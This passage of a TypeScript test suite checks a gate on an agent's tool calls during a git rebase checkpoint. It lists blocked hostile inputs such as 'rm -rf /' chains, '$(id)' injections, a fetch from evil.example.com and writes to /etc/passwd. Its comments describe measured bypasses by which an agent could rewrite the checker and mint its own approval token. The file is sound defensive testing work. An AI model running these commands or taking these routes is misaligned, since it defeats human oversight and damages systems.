  ok(!CHECKPOINT_WHITESPACE_REJECT.test(" "), "plain space must NOT be rejected");
  ok(CHECKPOINT_WHITESPACE_REJECT.test("\t"), "tab rejected");
  ok(CHECKPOINT_WHITESPACE_REJECT.test("\n"), "newline rejected");
  ok(CHECKPOINT_WHITESPACE_REJECT.test("\u00a0"), "NBSP rejected");
  ok(CHECKPOINT_WHITESPACE_REJECT.test("\u200b"), "zero-width rejected");
});

// ── #1418: the stale-branch remedy must be reachable at the gate ───────
// The circularity: the gate requires a CLEAR token; CLEAR requires
// not-behind (C4); not-behind requires a rebase; the gate blocked the rebase.
// These tests pin BOTH halves — the remedy set is admitted, everything that is
// not the remedy stays fail-closed, and no admitted command can execute
// arbitrary code.
section("#1418 escape — the stale-branch remedy (git fetch/rebase) is admitted");

// The remedy's `git fetch <token>` bound is SEMANTIC (round 5, F1): the token
// must be a configured remote, or a ref on one. Pinned here so the rows below do
// not depend on what remotes the checkout happens to carry.
const REMOTES = ["origin", "upstream"];

for (const cmd of [
  "git fetch",
  "git fetch origin",
  "git fetch upstream",
  "git rebase origin/main",
  "git rebase --autostash origin/main",
  "git rebase --continue",
  "git rebase --abort",
  "git rebase --skip",
  "git status",
  "git diff",
  "git diff origin/main",
]) {
  await test(`ALLOWED (remedy): ${cmd}`, () => {
    _setRemotesProbeForTest(() => REMOTES);
    try {
      const r = validateToolCall("bash", cmd, checkpointStep(), "gate");
      ok(!r.block, `remedy command must not be blocked: ${r.reason}`);
    } finally { _setRemotesProbeForTest(null); }
  });
}

for (const cmd of [
  "git push",
  "git commit -m x",
  "git merge origin/main",
  "git checkout main",
  "git reset --hard origin/main",
  "git clean -fd",
  "git stash",
  "git submodule update --init",
  "git rebase HEAD~2",
  "git status --porcelain",
  "git add -A",
  "git add --all",
  "git rebase --exec bash -c x",
  "git rebase -x id",
  "git rebase --onto origin/main HEAD",
  "git rebase --autostash",
  "git rebase --autostash --exec bash -c x",
  "git rebase --autostash origin/main && rm -rf /",
  "git status -s",
  "git fetch --upload-pack=evil",
  // #1418 review F2: a REFSPEC or a repository URL is not "a ref" —
  // `git fetch +refs/heads/x:refs/heads/y` writes a LOCAL ref non-fast-forward
  // (a discard of its previous position), and an arbitrary URL is a remote
  // this repo never agreed to fetch from.
  "git fetch +refs/heads/evil:refs/heads/main",
  "git fetch +refs/heads/x:refs/heads/y",
  "git fetch refs/heads/x:refs/heads/y",
  "git fetch https://evil.example.com/repo",
  "git rebase +refs/heads/x:refs/heads/y",
  "git -c core.pager=evil rebase origin/main",
  "git rebase origin/main && rm -rf /",
  "git fetch; rm -rf /",
  "git fetch && parallel_work_check.sh plan",
  "git rebase origin/main\nrm -rf /",
  "git rebase\torigin/main",
  "cd /tmp && git rebase origin/main",
  // #1418 review round 5, F1 — THE MEASURED BYPASS. A path is a fetch source, and
  // `git fetch <path>` + `git rebase FETCH_HEAD` lands content the gate never
  // reviewed (a rewritten checker = a minted CLEAR token). Two bounds: `_REF` may
  // not START with `.`/`/`, and the token must be a CONFIGURED remote.
  "git fetch /tmp/evil",
  "git fetch ./evil",
  "git fetch ../evil",
  "git fetch evil",                       // a bare relative path is still a path
  "git fetch tmp/evil",                   // `tmp` is not a configured remote
  "git fetch FETCH_HEAD",                 // not a configured remote either
  "git fetch file:///tmp/x",
  "git fetch origin:/tmp/evil",
  // #1418 review round 5, F4 — T1's declared coverage was NOT discriminating:
  // these pass/fail on the value class, not on the mandatory single space.
  "git add a;id",
  "git add a b;git push",
  "git add $(id)",
  "git add `id`",
  "git rm a;id",
  "git fetch a|id",
  "git add a>b",
  // #1418 review round 6, F4 — the T1 rows above pin `_PATH`; these pin `_REF`,
  // which had NO T1 row at all (widening `_REF` left the suite green).
  "git rebase origin/main;id",
  "git status origin/main;id",
  "git diff origin/main$(id)",
  "git fetch origin/main|id",
  // #1418 review round 6, F1 — the LANDING command. The rebase target is the ref
  // C4 measures and nothing else, so the round-5 forge cannot be re-opened by
  // rebasing onto an agent-pushed branch, onto FETCH_HEAD, or onto a path.
  "git rebase FETCH_HEAD",
  "git rebase refs/heads/main",
  "git rebase origin/ai-3175",
  "git rebase origin/../../evil-bare",
  "git rebase origin/",
  "git rebase evil",
  "git fetch origin/../../evil-bare",
  "git fetch origin//main",
  "git fetch origin/main",               // round 7, F3: a REPOSITORY positional, not a ref
  "git rebase upstream/main",            // round 7, F5: only the base C4 measures can clear C4
  // round 7, F1 — `git rebase --continue` IS A COMMIT, so `git add` outside the
  // unmerged set would stage and land the lane's uncommitted implementation.
  "git add src/a.ts",
  "git add .",
  "git add --all",
]) {
  await test(`BLOCKED (not the remedy / code-exec vector): ${cmd.replace(/\n/g, "\\n").replace(/\t/g, "\\t")}`, () => {
    _setRemotesProbeForTest(() => REMOTES);
    try {
      ok(validateToolCall("bash", cmd, checkpointStep(), "gate").block);
    } finally { _setRemotesProbeForTest(null); }
  });
}

// #1418 review round 5, F1 — the composed exploit, asserted as a CHAIN rather
// than as two independent rows. Round 5 closed this by bounding the fetch source;
// round 6 (F1) found the SAME chain still open through the landing command, so
// both halves are now bound: the source must be a configured remote, and the
// rebase target must be the ref C4 measures.
await test("#1418 F1 (round 5): `git fetch <path>` is refused, so the fetch→rebase FETCH_HEAD chain cannot inject a commit", () => {
  _setTokenFileForTest(null);
  _setRemotesProbeForTest(() => REMOTES);
  const step = makeStep({ name: "check", gate: "checkpoint", token_phase: "implement" });
  try {
    for (const source of ["/tmp/evil", "./evil", "evil", "tmp/evil", "file:///tmp/evil", "origin/../../evil-bare"]) {
      // Two bounds, two refusals: `_REF` rejects a leading `.`/`/` (and `:`), and
      // the tokens that DO pass the class are refused SEMANTICALLY — so only the
      // latter name the remote bound, and both must block.
      const r = validateToolCall("bash", `git fetch ${source}`, step, "gate");
      ok(r.block, `the fetch source must be refused: ${source}`);
    }
    for (const source of ["evil", "tmp/evil", "origin/../.."] ) {
      const r = validateToolCall("bash", `git fetch ${source}`, step, "gate");
      if (source !== "origin/../..") {
        ok((r.reason || "").includes("CONFIGURED remote"), `the SEMANTIC refusal names the bound (${source}): ${r.reason}`);
      }
    }
    ok(rebaseFetchTarget("git fetch evil") === "evil", "the token is extracted for the semantic check");
    ok(rebaseFetchTarget("git fetch") === null, "a bare fetch has no token to check (and needs none)");
    ok(rebaseFetchTarget("git fetch origin") === "origin", "a configured remote extracts as its own name");
    // review round 6, F6: the token is CAPTURED, not sliced off a fixed prefix.
    ok(rebaseFetchTarget("git  fetch origin") === "origin", "doubled space after `git` still parses the token");
    ok(rebaseFetchTarget("git fetch  origin") === "origin", "doubled space after `fetch` still parses the token");
    _setRemotesProbeForTest(() => REMOTES);
    ok(isConfiguredFetchSource("origin"), "a configured remote is a source");
    ok(!isConfiguredFetchSource("origin/main"), "a REPOSITORY positional with a slash is not (round 7, F3: git reads it as the path ./origin/main)");
    ok(!isConfiguredFetchSource("evil"), "a relative path is not");
    ok(!isConfiguredFetchSource("tmp/evil"), "a path whose first segment is not a remote is not");
    ok(!isConfiguredFetchSource("/tmp/evil"), "an absolute path is not");
    ok(!isConfiguredFetchSource("origin/../../evil-bare"), "`..` traversal under a configured remote is not (round 6, F1a)");
    ok(!isConfiguredFetchSource("origin//main"), "an empty segment is not");
    _setRemotesProbeForTest(() => []);
    ok(!isConfiguredFetchSource("origin"), "no configured remotes ⇒ fail closed");
    ok(configuredRemotes().length === 0, "configuredRemotes honours the probe");
  } finally { _setRemotesProbeForTest(null); }
});

// #1418 review round 6, F1 — THE LANDING COMMAND. Round 5 bounded the fetch token
// and left the rebase target unbounded, so `git rebase origin/<any-branch>`
// reproduced the forge against the real origin: the fleet pushes hundreds of lane
// branches, and one carrying a rewritten checker is a minted token. The target is
// now the ref C4 measures and nothing else.
await test("#1418 F1 (round 6): the rebase TARGET is bound to the ref C4 measures", () => {
  _setTokenFileForTest(null);
  _setRemotesProbeForTest(() => REMOTES);
  const step = makeStep({ name: "check", gate: "checkpoint", token_phase: "implement" });
  try {
    // admitted: the base branch of a configured remote, and the continuation flags
    for (const cmd of [
      "git rebase origin/main",
      "git rebase --autostash origin/main",
      "git rebase --continue",
      "git rebase --abort",
      "git rebase --skip",
    ]) {
      ok(!validateToolCall("bash", cmd, step, "gate").block, `admitted: ${cmd}`);
    }
    // refused: everything else that lands content
    for (const target of [
      "FETCH_HEAD",                 // the round-5 exploit's landing pad
      "origin/ai-3175",             // an agent-pushed lane branch
      "upstream/main",              // round 7, F5: another remote cannot clear C4
      "upstream/feature",
      "refs/heads/main",
      "refs/remotes/origin/main",
      "origin/../../evil-bare",     // a path spelling of a repository
      "origin/",
      "origin//main",
      "evil",
      "main",
      // ⛔ ROUND 10, P1 — A REF WHOSE NAME CONTAINS THE FLAG. `_REF` admits `-`,
      // and round 6's token was built with `.replace("--autostash", "")`, which
      // deletes the first occurrence ANYWHERE — so these normalised to
      // `origin/main` while git resolved the literal branch. Both were ADMITTED
      // at the previous head (measured), which is the round-6 forge back again:
      // the branch rewrites `parallel_work_check.sh`, and a bare `git fetch` +
      // this rebase lands it with `HEAD..origin/main == 0`.
      "origin/main--autostash",
      "origin/ma--autostashin",
      "origin/--autostash",
    ]) {
      const r = validateToolCall("bash", `git rebase ${target}`, step, "gate");
      ok(r.block, `refused: git rebase ${target}`);
    }
    // ...and the refusal names the bound for the tokens that reach the semantic layer
    const named = validateToolCall("bash", "git rebase origin/ai-3175", step, "gate");
    ok((named.reason || "").includes("base C4 measures"), `the refusal names the bound: ${named.reason}`);
    // the target extractor itself
    equal(rebaseTargetToken("git rebase origin/main"), "origin/main");
    equal(rebaseTargetToken("git rebase --autostash origin/main"), "origin/main");
    equal(rebaseTargetToken("git rebase --continue"), null, "a continuation flag is not a target");
    ok(isAllowedRebaseTarget("origin/main"), "the base C4 measures is allowed");
    ok(!isAllowedRebaseTarget("origin/ai-3175"), "another branch of the same remote is not");
    ok(!isAllowedRebaseTarget("upstream/main"), "another remote is not (C4 measures origin/main only)");
    ok(!isAllowedRebaseTarget("evil/main"), "a non-remote prefix is not");
    equal(CHECKER_BASE_REF, "origin/main", "the bound is the checker's own base ref");
  } finally { _setRemotesProbeForTest(null); }
});

// #1418 review round 10, P1 — THE SANITISER WAS A DELETION, NOT A PARSE.
// `command.slice(…).replace("--autostash", "")` removes the first occurrence
// ANYWHERE in the tail, so the token handed to the semantic bound stopped being
// the ref git resolves. Measured at the previous head:
//   rebaseTargetToken("git rebase origin/main--autostash")  === "origin/main"
//   rebaseTargetToken("git rebase origin/ma--autostashin")  === "origin/main"
// while git resolved `origin/main--autostash` / `origin/ma--autostashin`. The
// token is now the REGEX CAPTURE GROUP — the ref the pattern actually matched —
// so no substring surgery can rewrite what the bound judges.
await test("#1418 P1 (round 10): the rebase target is the CAPTURED ref, never a string with the flag deleted", () => {
  // the extractor is exact
  equal(rebaseTargetToken("git rebase origin/main"), "origin/main");
  equal(rebaseTargetToken("git rebase --autostash origin/main"), "origin/main");
  equal(rebaseTargetToken("git rebase --autostash  origin/main"), "origin/main", "the doubled space after the flag does not shift the capture");
  equal(rebaseTargetToken("git  rebase origin/main"), "origin/main", "a doubled space after the verb does not shift it either");
  equal(rebaseTargetToken("git rebase origin/main--autostash"), "origin/main--autostash", "a ref NAMED like the flag keeps its name");
  equal(rebaseTargetToken("git rebase --autostash origin/main--autostash"), "origin/main--autostash", "…and the flag is only stripped where it IS the flag");
  equal(rebaseTargetToken("git rebase origin/ma--autostashin"), "origin/ma--autostashin", "…including mid-name");
  equal(rebaseTargetToken("git rebase --continue"), null, "a continuation verb has no target");
  equal(rebaseTargetToken("git rebase --exec id origin/main"), null, "an arbitrary-code flag is not a target");
  // ⛔ AND THE BOUND, NOT JUST THE PARSER: these are the spellings that scored
  // `origin/main` at the previous head. The token must be REFUSED both by the
  // class and by the semantic bound.
  _setTokenFileForTest(null);
  _setRemotesProbeForTest(() => REMOTES);
  const step = makeStep({ name: "check", gate: "checkpoint", token_phase: "implement" });
  try {
    for (const cmd of [
      "git rebase origin/main--autostash",
      "git rebase origin/ma--autostashin",
      "git rebase --autostash origin/main--autostash",
      "git rebase --autostash origin/ma--autostashin",
    ]) {
      const r = validateToolCall("bash", cmd, step, "gate");
      ok(r.block, `refused at the gate: ${cmd} (token was the real ref, not origin/main)`);
    }
    ok(!isAllowedRebaseTarget("origin/main--autostash"), "the semantic bound agrees");
    ok(!isAllowedRebaseTarget("origin/ma--autostashin"), "…and for the mid-name spelling");
  } finally { _setRemotesProbeForTest(null); _setTokenFileForTest(null); }
});

// #1418 review round 7, F1 — THE LANDING CHAIN. `git add` was unbounded and the
// comment justified it with "`git commit` stays blocked, so this can never land
// anything" — but `git rebase --continue` IS the commit. Composed, the two
// admitted commands staged the lane's uncommitted implementation and committed
// it, which is exactly the work this checkpoint holds back until CLEAR. `git add`
// now carries the same UNMERGED bound as `git rm`.
await test("#1418 F1 (round 7): `git add` outside the unmerged set is refused, so add→--continue cannot land the implementation", () => {
  _setTokenFileForTest(null);
  const step = makeStep({ name: "check", gate: "checkpoint", token_phase: "implement" });
  try {
    _setConflictedProbeForTest(() => ["shared.txt"]);
    // the conflict resolution itself is admitted (that is what the escape is for)
    ok(!validateToolCall("bash", "git add shared.txt", step, "gate").block, "staging the conflict resolution is the remedy");
    ok(!validateToolCall("bash", "git  add shared.txt", step, "gate").block, "doubled space still parses (round 7, F4)");
    ok(!validateToolCall("bash", "git   add shared.txt", step, "gate").block, "three spaces also parse — the OLD slice produced ['m','shared.txt'] here");
    // the implementation is not
    for (const cmd of [
      "git add src_impl.txt",
      "git add src_impl.txt another_impl.ts",
      "git add .",
      "git add shared.txt src_impl.txt",
    ]) {
      const r = validateToolCall("bash", cmd, step, "gate");
      ok(r.block, `staging outside the unmerged set is refused: ${cmd}`);
    }
    const named = validateToolCall("bash", "git add src_impl.txt", step, "gate");
    ok((named.reason || "").includes("UNMERGED"), `the refusal names the bound: ${named.reason}`);
    ok((named.reason || "").includes("COMMIT"), "...and explains WHY (--continue is a commit)");
    // the target extractor is capture-based, so three spaces cannot shift the parse
    deepEqual(rebaseAddTargets("git   add shared.txt", process.cwd()), [resolve("shared.txt")], "three spaces parse to the same target");
    deepEqual(rebaseAddTargets("git add", process.cwd()), null, "no targets is not a match");
  } finally { _setConflictedProbeForTest(null); }
});

// #1418 review round 8, F1 — A DIRECTORY TARGET IS A PATHSPEC, NOT A PATH.
// The round-7 bound compared STRINGS, so an unmerged path that is a DIRECTORY on
// disk (a file/directory conflict) matched — and `git add <dir>` stages the whole
// subtree, untracked files included. Measured on a real file/directory conflict:
// `git add sub` staged `sub`, `sub/a.txt` and `sub~HEAD`, i.e. two files in no
// unmerged stage. Combined with `git rebase --continue` (a commit) that lands
// unreviewed work through a spelling the string bound cannot see.
await test("#1418 F1 (round 8): a DIRECTORY target is refused — `git add <dir>` is a pathspec and stages the subtree", () => {
  const base = mkdtempSync(join(tmpdir(), "ckpt-dirps-"));
  const step = makeStep({ name: "check", gate: "checkpoint", token_phase: "implement" });
  try {
    const dir = join(base, "sub");
    const file = join(base, "shared.txt");
    mkdirSync(dir, { recursive: true });
    writeFileSync(join(dir, "a.txt"), "untracked impl\n");
    writeFileSync(file, "resolution\n");
    _setTokenFileForTest(null);
    // the unmerged set names the DIRECTORY path — exactly the file/directory shape
    _setConflictedProbeForTest(() => [dir]);
    const r = validateToolCall("bash", `git add ${dir}`, step, "gate");
    ok(r.block, "`git add <dir>` is refused despite being in the unmerged set");
    ok((r.reason || "").includes("DIRECTORY"), `the refusal names the pathspec bound: ${r.reason}`);
    ok(validateToolCall("bash", `git add ${dir}/`, step, "gate").block, "a trailing slash does not launder it");
    ok(validateToolCall("bash", `git rm ${dir}`, step, "gate").block, "`git rm <dir>` is refused too (git needs -r, which is blocked)");
    // ⛔ AND THE MESSAGE MUST NOT PRESCRIBE THE COMMAND THIS CHECK REFUSES (review
    // round 9, F4). It used to say a file/directory conflict "is resolved by
    // `git rm` on the path" — twelve words before the same check refused
    // `git rm <dir>`. A lane following it loops on the refusal, and three
    // consecutive blocks PARK the checkpoint.
    const rmReason = validateToolCall("bash", `git rm ${dir}`, step, "gate").reason || "";
    ok(!rmReason.includes("is resolved by `git rm`"), `the refusal no longer prescribes the refused command: ${rmReason}`);
    ok(/escalate/i.test(rmReason), `...and it names the honest exit (escalate): ${rmReason}`);
    // the honest, narrow command still works
    _setConflictedProbeForTest(() => [file]);
    ok(!validateToolCall("bash", `git add ${file}`, step, "gate").block, "a conflicted FILE is still stageable");
  } finally { _setConflictedProbeForTest(null); _setTokenFileForTest(null); rmSync(base, { recursive: true, force: true }); }
});

await test("#1418 the remedy is NOT phase-gated (a git command carries no phase — the wrong-phase guard must not fire)", () => {
  const step = makeStep({ name: "check", gate: "checkpoint", token_phase: "implement" });
  const r = validateToolCall("bash", "git rebase origin/main", step, "gate");
  ok(!r.block, "remedy allowed regardless of the step's token_phase");
  ok(!(r.reason || "").includes("would write phase"), "the wrong-phase guard did not fire on a git command");
});

await test("#1418 the full stale-branch loop closes at ONE pending checkpoint: STALE → fetch/rebase → checker → CLEAR", () => {
  _setTokenFileForTest(null); // pending: no token at all (exactly what a STALE verdict leaves)
  const step = makeStep({ name: "check", gate: "checkpoint", token_phase: "implement" });
  const loop = [
    "parallel_work_check.sh implement", // C4: STALE behind-origin → writes NO token
    "git fetch",                        // remedy step 1
    "git rebase origin/main",           // remedy step 2
    "parallel_work_check.sh implement", // C4 now CLEAR → token written
  ];
  for (const cmd of loop) {
    const r = validateToolCall("bash", cmd, step, "gate");
    ok(!r.block, `step of the remediation loop must be reachable: ${cmd} — ${r.reason}`);
  }
});

// #1418 review F1: the CONFLICT path of the remedy. `git rebase` only replays
// and `git add` only stages what is on disk — so without an admitted WRITE, a
// rebase stopped on a content conflict could only `--skip` (discard the
// commit), `--abort` (straight back to the STALE state) or stage the conflict
// markers. edit/write are admitted ONLY while a rebase is in progress.
await test("#1418 F1: edit/write are BLOCKED at a pending checkpoint when no rebase is in progress", () => {
  _setTokenFileForTest(null);
  _setRebaseProbeForTest(() => false);
  try {
    ok(validateToolCall("edit", "a.ts", checkpointStep(), "gate").block, "edit blocked outside a rebase");
    ok(validateToolCall("write", "a.ts", checkpointStep(), "gate").block, "write blocked outside a rebase");
  } finally { _setRebaseProbeForTest(null); }
});

await test("#1418 F1: edit/write are ADMITTED mid-rebase for the CONFLICTED path only", () => {
  _setTokenFileForTest(null);
  _setRebaseProbeForTest(() => true);
  _setConflictedProbeForTest(() => ["src/conflicted.ts", "deep/dir/b.ts"]);
  try {
    ok(!validateToolCall("edit", "", checkpointStep(), "gate", "src/conflicted.ts").block, "edit admitted on a conflict");
    ok(!validateToolCall("write", "", checkpointStep(), "gate", "src/conflicted.ts").block, "write admitted on a conflict");
    ok(!validateToolCall("write", "", checkpointStep(), "gate", "deep/dir/b.ts").block, "nested conflicted path admitted");
  } finally { _setRebaseProbeForTest(null); _setConflictedProbeForTest(null); }
});

// #1418 review round 3, F2 — a WORKTREE-WIDE allowance reached the artefacts
// that DECIDE this gate: scripts/parallel_work_check.{sh,py} mints the PASS
// token, and enforcement/dangerous-ops.txt is the skill-enforcer manifest. Both
// are inside the checkout, so "inside the worktree" bounded the wrong thing.
// The bound is now the set git reports as UNMERGED — a stopped rebase asks for
// its conflicted files and nothing else.
await test("#1418 F2 (round 3): mid-rebase writes are REFUSED for every non-conflicted path, incl. the gate's own artefacts", () => {
  _setTokenFileForTest(null);
  const step = checkpointStep();
  const tok = join(process.cwd(), ".mid-rebase-token.json");
  try {
    _setRebaseProbeForTest(() => true);
    _setConflictedProbeForTest(() => ["src/conflicted.ts"]);
    _setTokenFileForTest(tok);
    const denied: Array<[string, string]> = [
      ["the checker that mints the token", "scripts/parallel_work_check.py"],
      ["the checker wrapper", "scripts/parallel_work_check.sh"],
      ["the skill-enforcer manifest", "enforcement/dangerous-ops.txt"],
      // ⛔ LABEL CORRECTED (review round 10, P3): this path is refused by the
      // UNMERGED-SET bound (the probe above names only `src/conflicted.ts`), NOT
      // by identity — the identity list protects the artefacts that MINT the
      // token and the manifest, and deliberately does not protect this file,
      // because a lane rebasing onto a moving main hits a conflict in it
      // routinely and must be able to resolve it. Declared, not implied.
      ["the sequence-enforcer itself (refused by the UNMERGED set, not identity)", "extensions/sequence-enforcer/index.ts"],
      ["the operator force-pass file", "/tmp/parallel-check-force.json"],
      ["an absolute path outside the worktree", "/etc/passwd"],
      ["a traversal escape", "../../etc/passwd"],
      ["the token file, by IDENTITY (inside the tree)", tok],
      ["a git hook (git dir)", ".git/hooks/pre-commit"],
      ["the git config", ".git/config"],
      ["an unconflicted but in-tree source file", "src/other.ts"],
      ["an empty target", ""],
    ];
    for (const [label, target] of denied) {
      ok(validateToolCall("write", "", step, "gate", target).block, `write refused: ${label}`);
      ok(validateToolCall("edit", "", step, "gate", target).block, `edit refused: ${label}`);
    }
    ok(validateToolCall("write", "", step, "gate").block, "no target at all → blocked");
    ok(validateToolCall("write", "", step, "gate", 42).block, "non-string target → blocked");
    // ⛔ THE WINDOW IS "rebase in progress OR an unmerged path exists" (review
    // round 9, F2), so the no-rebase arm alone is NOT a refusal. This row used to
    // assert "no rebase ⇒ even a conflicted path is blocked", which pins the
    // INVERTED state an autostash reapply leaves behind (see the F2 row below).
    _setRebaseProbeForTest(() => false);
    ok(!validateToolCall("write", "", step, "gate", "src/conflicted.ts").block, "no rebase but an UNMERGED path → the conflicted path is writable (round 9, F2)");
    _setConflictedProbeForTest(() => []);
    ok(validateToolCall("write", "", step, "gate", "src/conflicted.ts").block, "no rebase AND no unmerged path → blocked, as before");
  } finally { _setRebaseProbeForTest(null); _setConflictedProbeForTest(null); _setTokenFileForTest(null); }
});

// #1418 review round 4, F1 — EACH DECLARED BOUND NEEDS ITS OWN DISCRIMINATING ROW.
// Round 3 ordered the unmerged-set test FIRST, so every refused path below was
// refused there and never reached the ledger / git-dir / containment checks —
// deleting any of those left the suite green. Each row here seeds the refused
// path INTO the conflicted set, so the ONLY thing that can refuse it is the
// bound the row names.
await test("#1418 F1 (round 4): each bound refuses INDEPENDENTLY of the unmerged set", () => {
  _setTokenFileForTest(null);
  _setRebaseProbeForTest(() => true);
  const step = checkpointStep();
  const tok = join(process.cwd(), ".mid-rebase-token.json");
  try {
    _setTokenFileForTest(tok);
    // (a) the TOKEN ledger, refused by identity even though it IS the unmerged path
    _setConflictedProbeForTest(() => [".mid-rebase-token.json"]);
    ok(validateToolCall("write", "", step, "gate", tok).block, "ledger identity refuses an UNMERGED token path");
    // (b) the FORCE-PASS ledger, same way. ⛔ The force file is relocated INSIDE the
    // worktree for this row (review round 5, F1): with its default /tmp path the
    // call was refused by CONTAINMENT before the ledger check ran, so deleting
    // `forceFile()` from the ledger array left this row green — an assertion
    // shadowed by a neighbouring bound, which is the class rounds 2/4 named.
    const forceP = join(process.cwd(), ".mid-rebase-force.json");
    _setForceFileForTest(forceP);
    _setConflictedProbeForTest(() => [".mid-rebase-force.json"]);
    ok(validateToolCall("write", "", step, "gate", forceP).block, "ledger identity refuses an UNMERGED force-pass path");
    _setForceFileForTest(null);
    // (c) the git dir
    _setConflictedProbeForTest(() => [".git/config"]);
    ok(validateToolCall("write", "", step, "gate", ".git/config").block, "git dir refuses an 'unmerged' .git path");
    // (d) containment
    _setConflictedProbeForTest(() => ["/etc/passwd"]);
    ok(validateToolCall("write", "", step, "gate", "/etc/passwd").block, "containment refuses an outside 'unmerged' path");
  } finally { _setRebaseProbeForTest(null); _setConflictedProbeForTest(null); _setTokenFileForTest(null); }
});

await test("#1418 F2 (round 4): a SYMLINK onto a ledger is refused through the canonical form", () => {
  const base = mkdtempSync(join(tmpdir(), "ckpt-link-"));
  try {
    const tok = join(base, "token.json");
    writeFileSync(tok, "{}");
    const link = join(base, "innocent.ts");
    symlinkSync(tok, link);
    _setTokenFileForTest(tok);
    _setRebaseProbeForTest(() => true);
    _setConflictedProbeForTest(() => ["innocent.ts"]);
    ok(validateToolCall("write", "", checkpointStep(), "gate", link).block, "the symlink is refused as the token file");
    ok(!checkpointWriteTargetAllowed(link, base), "canonical identity, not lexical spelling");
  } finally { _setRebaseProbeForTest(null); _setConflictedProbeForTest(null); _setTokenFileForTest(null); rmSync(base, { recursive: true, force: true }); }
});

await test("#1418 F1b (round 4): the HANDLER passes input.path to the allowance (the plumbing has its own row)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "gate", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined }, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      _setTokenFileForTest(null);
      _setRebaseProbeForTest(() => true);
      _setConflictedProbeForTest(() => ["src/conflicted.ts"]);
      const allowed = await handlers.tool_call!({ toolName: "write", toolCallId: "w-ok", input: { path: "src/conflicted.ts", content: "x" } });
      ok(!allowed || !allowed.block, "handler honours input.path for an unmerged target");
      const denied = await handlers.tool_call!({ toolName: "write", toolCallId: "w-bad", input: { path: "scripts/parallel_work_check.py", content: "x" } });
      ok(denied && denied.block, "handler refuses a non-unmerged target (so input.path really arrived)");
      const noPath = await handlers.tool_call!({ toolName: "write", toolCallId: "w-nopath", input: {} });
      ok(noPath && noPath.block, "a write with NO path is blocked (fail-closed)");
    });
  } finally { auditRelease(); _setRebaseProbeForTest(null); _setConflictedProbeForTest(null); _setTokenFileForTest(null); }
});

// #1418 review round 4, F3 — a delete/modify or rename/delete conflict is
// resolved by REMOVING the path, and `git rm` was blocked while the guidance
// told the lane to `git add` it back. Admitted, bounded to the UNMERGED set.
await test("#1418 F3 (round 4): `git rm` is admitted for an UNMERGED path and refused for anything else", () => {
  _setTokenFileForTest(null);
  const step = makeStep({ name: "check", gate: "checkpoint", token_phase: "implement" });
  try {
    _setConflictedProbeForTest(() => ["src/gone.ts"]);
    ok(!validateToolCall("bash", "git rm src/gone.ts", step, "gate").block, "rm of the unmerged path is the deletion resolution");
    ok(!validateToolCall("bash", "git fetch", step, "gate").block, "the rest of the remedy is unaffected");
    const stray = validateToolCall("bash", "git rm src/live.ts", step, "gate");
    ok(stray.block, "rm of a NON-unmerged path is refused");
    ok((stray.reason || "").includes("UNMERGED"), "the refusal names the bound");
    ok(validateToolCall("bash", "git rm -rf src", step, "gate").block, "flags stay blocked (leading -)");
    ok(validateToolCall("bash", "git rm src/gone.ts && rm -rf /", step, "gate").block, "chaining stays blocked");
  } finally { _setConflictedProbeForTest(null); }
});

await test("#1418 F1 (round 5): the gate's GRADER is refused by IDENTITY even when it IS the conflict", () => {
  // Round 3 bounded writes to the UNMERGED set, which refuses the grader only
  // while the grader is NOT the conflict — so a branch conflicting ON the
  // checker could rewrite it and mint its own CLEAR token. The identity bound
  // must hold whatever the unmerged set says.
  _setTokenFileForTest(null);
  _setRebaseProbeForTest(() => true);
  const step = checkpointStep();
  try {
    for (const artefact of [
      "scripts/parallel_work_check.py",
      "scripts/parallel_work_check.sh",
      "enforcement/dangerous-ops.txt",
    ]) {
      // seed the artefact INTO the unmerged set: the unmerged bound cannot be
      // what refuses it, so a green row here can only come from the identity bound
      _setConflictedProbeForTest(() => [artefact]);
      ok(!checkpointWriteTargetAllowed(artefact, process.cwd()), `${artefact}: identity refuses an UNMERGED artefact`);
      ok(validateToolCall("write", "", step, "gate", artefact).block, `${artefact}: write refused mid-rebase`);
      ok(validateToolCall("edit", "", step, "gate", artefact).block, `${artefact}: edit refused mid-rebase`);
    }
    // ...and an ORDINARY unmerged path in the same window is still admitted, so
    // the identity bound did not simply close the whole allowance.
    _setConflictedProbeForTest(() => ["src/conflicted.ts"]);
    ok(!validateToolCall("write", "", step, "gate", "src/conflicted.ts").block, "an ordinary conflict is still writable");
  } finally { _setRebaseProbeForTest(null); _setConflictedProbeForTest(null); _setTokenFileForTest(null); }
});

await test("#1418 F2 (round 6): a DANGLING symlink at an unmerged path is refused — the write must not land on its target", () => {
  // `canonicalPath` uses existsSync, which FOLLOWS links: a dangling link reads as
  // non-existent, so the link PATH is returned and the identity bound never sees
  // the target — measured as a write creating the force-pass ledger OUTSIDE the
  // checkout. The link shape is now refused structurally, so both the existing- and
  // the dangling-target cases are covered.
  const base = mkdtempSync(join(tmpdir(), "ckpt-dangling-"));
  try {
    const outside = join(base, "force-outside.json");   // deliberately NOT created
    const link = join(base, "innocent.ts");
    symlinkSync(outside, link);                         // dangling: target absent
    equal(existsSync(outside), false, "the fixture target really dangles");
    _setTokenFileForTest(null);
    _setRebaseProbeForTest(() => true);
    _setConflictedProbeForTest(() => ["innocent.ts"]);
    ok(!checkpointWriteTargetAllowed(link, base), "a dangling symlink is refused");
    ok(validateToolCall("write", "", checkpointStep(), "gate", link).block, "validateToolCall refuses it too");
    ok(!existsSync(outside), "nothing was created at the target");
    // control: an ordinary unmerged file in the same window is still writable
    writeFileSync(join(base, "normal.ts"), "x\n");
    _setConflictedProbeForTest(() => ["normal.ts"]);
    ok(checkpointWriteTargetAllowed(join(base, "normal.ts"), base), "an ordinary file is still admitted");
  } finally { _setRebaseProbeForTest(null); _setConflictedProbeForTest(null); _setTokenFileForTest(null); rmSync(base, { recursive: true, force: true }); }
});

await test("#1418 F3 (round 6): the identity and git-dir bounds are resolved from the TOP LEVEL, so a subdir cwd protects them too", () => {
  const base = mkdtempSync(join(tmpdir(), "ckpt-subident-"));
  try {
    const repo = join(base, "repo");
    const sub = join(repo, "deep", "dir");
    mkdirSync(sub, { recursive: true });
    const g = (...a: string[]) => execFileSync("git", a, { cwd: repo, encoding: "utf-8", stdio: ["ignore", "pipe", "ignore"] });
    g("init", "-q", "-b", "main");
